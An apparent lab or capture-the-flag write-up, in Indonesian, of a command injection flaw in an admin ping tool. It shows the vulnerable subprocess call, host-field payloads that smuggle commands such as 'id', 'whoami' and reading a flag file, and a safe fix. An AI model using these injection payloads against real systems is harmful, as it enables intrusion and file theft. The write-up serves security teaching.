# Command Injection (Utilitas Ping Admin)

Input host dari pengguna dimasukkan langsung ke perintah shell.

## Lokasi

- `/admin/ping` (perlu sesi admin, dapat diperoleh lewat vuln SQL injection login)

## Kode Rentan

```python
out = subprocess.run("ping -c 2 %s" % host, shell=True, capture_output=True, text=True, timeout=10)
```

`shell=True` + konkatenasi = input dijalankan sebagai perintah shell.

## Payload

```
host = 127.0.0.1; id
host = $(whoami)
host = ;pwd;ls ../..        # cari dulu posisi berkas flag
host = ;cat ../../flag_discovery/flag_cmd.txt    # (di container: cwd=/app; sesuaikan jika jalan dari repo root: tanpa ../..)
```

Terverifikasi: output `uid=0(root)` muncul di halaman hasil (container lab berjalan
sebagai root di dalamnya), dan berkas flag terbaca.

## Versi Aman

```python
import shlex, subprocess
out = subprocess.run(["ping", "-c", "2", host], shell=False, capture_output=True, text=True, timeout=10)
```

- Panggil perintah sebagai list argumen dengan `shell=False`; shell tidak terlibat
- Validasi format host (regex domain/IP) sebelum dipakai
- Pertanyaan yang lebih penting: apakah fitur ini perlu ada? Hapus fitur utilitas
  dari aplikasi web biasanya pilihan terbaik
